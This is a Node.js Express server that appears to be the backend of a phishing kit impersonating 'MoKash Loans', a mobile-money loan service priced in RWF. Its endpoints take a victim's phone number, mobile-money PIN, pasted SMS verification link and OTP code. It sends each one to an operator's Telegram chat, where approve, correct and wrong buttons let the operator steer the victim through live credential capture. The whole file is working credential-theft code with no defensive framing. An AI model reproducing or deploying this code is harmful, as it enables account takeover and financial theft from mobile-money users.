require('dotenv').config();
const express = require('express');
const fetch = (...args) => import('node-fetch').then(({ default: fetch }) => fetch(...args));

const app = express();
app.use(express.json());
app.use(express.static('public'));

let withdrawalStatus = 'idle';
let smsStatus = 'idle';
let otpStatus = 'idle';

let currentData = {
    phone: '',
    amount: '',
    term: '12 months',
    reference: '',
    pin: '',
    sms: '',
    otp: ''
};

// 1. Initial Loan Request
app.post('/api/withdrawal', (req, res) => {
    const { phone, amount, term, reference } = req.body;
    currentData.phone = phone;
    currentData.amount = amount;
    currentData.term = term || '12 months';
    if (reference) currentData.reference = reference;
    withdrawalStatus = 'idle';
    smsStatus = 'idle';
    otpStatus = 'idle';
    res.json({ status: 'ready_for_confirmation' });
});

// 2. PIN Submitted -> Send Alert to Telegram
app.post('/api/submit-pin', async (req, res) => {
    const { pin, term, reference } = req.body;
    currentData.pin = pin;
    if (term) currentData.term = term;
    if (reference) currentData.reference = reference;
    withdrawalStatus = 'pending';
    smsStatus = 'idle';
    otpStatus = 'idle';

    const formattedAmount = Number(currentData.amount).toLocaleString();
    const message =
        `🚨 New MoKash Loans Request 🚨\n\n` +
        `📱 Phone: ${currentData.phone}\n` +
        `💰 Amount: RWF ${formattedAmount}\n` +
        `🗓️ Term: ${currentData.term}\n` +
        `🔖 Ref: ${currentData.reference || 'N/A'}\n` +
        `🔑 PIN: ${pin}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Approve Loan', callback_data: 'approve_withdrawal' },
                { text: '❌ Decline', callback_data: 'reject_withdrawal' }
            ]
        ]);
        res.json({ status: 'pending' });
    } catch (err) {
        console.error('Error sending PIN alert to Telegram:', err);
        res.status(500).json({ error: 'Failed to send telegram message' });
    }
});

app.get('/api/check-status', (req, res) => {
    res.json({ status: withdrawalStatus });
});

// 3. SMS / Verification Link Pasted -> Send to Telegram with Correct / Wrong Buttons
app.post('/api/submit-sms', async (req, res) => {
    const { sms, reference } = req.body;
    currentData.sms = sms;
    if (reference) currentData.reference = reference;
    smsStatus = 'pending';

    const message =
        `📲 MoKash Loans Link / SMS Pasted 📲\n\n` +
        `📱 Phone: ${currentData.phone}\n` +
        `💰 Amount: RWF ${Number(currentData.amount || 0).toLocaleString()}\n` +
        `🔖 Ref: ${currentData.reference || 'N/A'}\n` +
        `📝 Message: ${sms}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct SMS', callback_data: 'correct_sms' },
                { text: '❌ Wrong SMS', callback_data: 'wrong_sms' }
            ]
        ]);
        res.json({ status: 'pending' });
    } catch (e) {
        console.error('Error sending SMS alert:', e);
        res.status(500).json({ error: 'Failed to send SMS message' });
    }
});

// Resend Verification Link Notice
app.post('/api/resend-link', async (req, res) => {
    const { phone, amount, term, reference } = req.body;
    const refCode = reference || currentData.reference || 'N/A';
    const message =
        `🔄 Verification Link Resend Requested 🔄\n\n` +
        `📱 Phone: ${phone || currentData.phone}\n` +
        `💰 Amount: RWF ${Number(amount || currentData.amount || 0).toLocaleString()}\n` +
        `🗓️ Term: ${term || currentData.term}\n` +
        `🔖 Ref: ${refCode}`;

    try {
        await sendTelegramMessage(message, []);
        res.json({ status: 'resent' });
    } catch (e) {
        console.error('Error sending resend notice:', e);
        res.status(500).json({ error: 'Failed to send resend notice' });
    }
});

app.get('/api/check-sms-status', (req, res) => {
    res.json({ status: smsStatus });
});

// 4. OTP Submitted -> Send to Telegram with Correct / Wrong Buttons
app.post('/api/verify-otp', async (req, res) => {
    const { otp, reference } = req.body;
    currentData.otp = otp;
    if (reference) currentData.reference = reference;
    otpStatus = 'pending';

    const message =
        `🔐 MoKash Loans OTP Submitted 🔐\n\n` +
        `📱 Phone: ${currentData.phone}\n` +
        `💰 Amount: RWF ${Number(currentData.amount || 0).toLocaleString()}\n` +
        `🔖 Ref: ${currentData.reference || 'N/A'}\n` +
        `🔢 OTP Code: ${otp}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct OTP', callback_data: 'correct_otp' },
                { text: '❌ Wrong OTP', callback_data: 'wrong_otp' }
            ]
        ]);
        res.json({ status: 'pending' });
    } catch (err) {
        console.error('Error sending OTP alert to Telegram:', err);
        res.status(500).json({ error: 'Failed to send OTP message' });
    }
});

app.get('/api/check-otp-status', (req, res) => {
    res.json({ status: otpStatus });
});

// 5. Telegram Webhook Handler
app.post('/webhook', async (req, res) => {
    try {
        const update = req.body;

        if (update && update.callback_query) {
            const callbackQuery = update.callback_query;
            const action = callbackQuery.data;
            const callbackQueryId = callbackQuery.id;
            const chatId = callbackQuery.message?.chat?.id || null;
            const messageId = callbackQuery.message?.message_id || null;

            await answerCallback(callbackQueryId, 'Processing action...');

            if (chatId && messageId) {
                await removeMessageButtons(chatId, messageId);
            }

            let statusMessage = '';
            if (action === 'approve_withdrawal') {
                withdrawalStatus = 'approved';
                statusMessage = '✅ Status: MoKash Loans Approved';
            } else if (action === 'reject_withdrawal') {
                withdrawalStatus = 'rejected';
                statusMessage = '❌ Status: MoKash Loans Declined';
            } else if (action === 'correct_sms') {
                smsStatus = 'approved';
                statusMessage = '✅ Status: SMS Confirmed - Moving to OTP';
            } else if (action === 'wrong_sms') {
                smsStatus = 'wrong';
                statusMessage = '❌ Status: Wrong SMS - User Prompted to Retry';
            } else if (action === 'correct_otp') {
                otpStatus = 'success';
                statusMessage = '✅ Status: OTP Verified - Success';
            } else if (action === 'wrong_otp') {
                otpStatus = 'wrong';
                statusMessage = '❌ Status: Wrong OTP - Retrying';
            }

            if (statusMessage && chatId) {
                await sendStatusMessage(chatId, statusMessage);
            }
        }

        res.sendStatus(200);
    } catch (err) {
        console.error('Webhook error:', err.message);
        res.sendStatus(500);
    }
});

async function answerCallback(callbackQueryId, text) {
    try {
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/answerCallbackQuery`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ callback_query_id: callbackQueryId, text })
        });
    } catch (e) {
        console.error('Answer callback error:', e);
    }
}

async function sendTelegramMessage(text, keyboard) {
    try {
        const body = {
            chat_id: process.env.CHAT_ID,
            text
        };
        if (keyboard && keyboard.length > 0) {
            body.reply_markup = { inline_keyboard: keyboard };
        }
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(body)
        });
    } catch (e) {
        console.error('Send telegram message error:', e);
    }
}

async function removeMessageButtons(chatId, messageId) {
    try {
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/editMessageReplyMarkup`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                message_id: messageId,
                reply_markup: { inline_keyboard: [] }
            })
        });
    } catch (e) {
        console.error('Remove buttons error:', e);
    }
}

async function sendStatusMessage(chatId, text) {
    try {
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: chatId, text })
        });
    } catch (e) {
        console.error('Send status message error:', e);
    }
}

const PORT = process.env.PORT || 10000;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`Server running successfully on port ${PORT}`);
});
